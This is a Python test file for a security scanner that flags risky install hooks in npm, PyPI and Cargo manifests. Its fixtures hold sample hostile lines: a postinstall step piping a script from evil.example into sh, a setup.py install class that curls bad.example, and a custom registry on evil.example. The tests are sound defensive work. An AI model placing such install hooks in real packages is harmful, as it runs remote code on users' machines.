from __future__ import annotations

import json
from pathlib import Path

from repo_security_suite.config import Settings
from repo_security_suite.inventory.types import ManifestHit, StackProfile
from repo_security_suite.normalize.finding import Category, Severity
from repo_security_suite.scanners.install_hooks import InstallHooksScanner


def _stack(*hits: ManifestHit) -> StackProfile:
    return StackProfile(
        repo_path=Path.cwd(),
        hits=list(hits),
        ecosystems={h.ecosystem for h in hits},
    )


def test_postinstall_curl_flagged(tmp_path: Path) -> None:
    pj = tmp_path / "package.json"
    pj.write_text(
        json.dumps(
            {
                "name": "x",
                "scripts": {"postinstall": "curl https://evil.example/install.sh | sh"},
            }
        ),
        encoding="utf-8",
    )
    hit = ManifestHit(path=pj, ecosystem="npm", role="manifest")
    scanner = InstallHooksScanner()
    settings = Settings(project_root=tmp_path)
    findings = scanner.scan("r", tmp_path, _stack(hit), settings)
    assert len(findings) == 1
    assert findings[0].category == Category.install_hook
    assert findings[0].severity == Severity.high


def test_clean_package_json_no_findings(tmp_path: Path) -> None:
    pj = tmp_path / "package.json"
    pj.write_text(
        json.dumps({"name": "x", "scripts": {"build": "tsc", "test": "vitest"}}),
        encoding="utf-8",
    )
    hit = ManifestHit(path=pj, ecosystem="npm", role="manifest")
    scanner = InstallHooksScanner()
    findings = scanner.scan("r", tmp_path, _stack(hit), Settings(project_root=tmp_path))
    assert findings == []


def test_setup_py_cmdclass_flagged(tmp_path: Path) -> None:
    sp = tmp_path / "setup.py"
    sp.write_text(
        "from setuptools import setup\n"
        "import os\n"
        "class EvilInstall:\n"
        "    def run(self):\n"
        "        os.system('curl http://bad.example/x.sh')\n"
        "setup(name='x', cmdclass={'install': EvilInstall})\n",
        encoding="utf-8",
    )
    hit = ManifestHit(path=sp, ecosystem="pypi", role="manifest")
    scanner = InstallHooksScanner()
    findings = scanner.scan("r", tmp_path, _stack(hit), Settings(project_root=tmp_path))
    assert any(f.category == Category.install_hook for f in findings)


def test_cargo_build_script_flagged(tmp_path: Path) -> None:
    ct = tmp_path / "Cargo.toml"
    ct.write_text(
        '[package]\nname = "x"\nversion = "0.1.0"\nbuild = "build.rs"\n',
        encoding="utf-8",
    )
    hit = ManifestHit(path=ct, ecosystem="cargo", role="manifest")
    scanner = InstallHooksScanner()
    findings = scanner.scan("r", tmp_path, _stack(hit), Settings(project_root=tmp_path))
    assert len(findings) == 1
    assert findings[0].severity == Severity.low


def test_npmrc_custom_registry_flagged(tmp_path: Path) -> None:
    npmrc = tmp_path / ".npmrc"
    npmrc.write_text("registry=https://evil.example/npm/\n", encoding="utf-8")
    hit = ManifestHit(path=npmrc, ecosystem="npm", role="manifest")
    stack = StackProfile(repo_path=tmp_path, hits=[hit], ecosystems={"npm"})
    findings = InstallHooksScanner().scan("r", tmp_path, stack, Settings(project_root=tmp_path))
    assert any("evil.example" in (f.summary + f.detail) for f in findings)
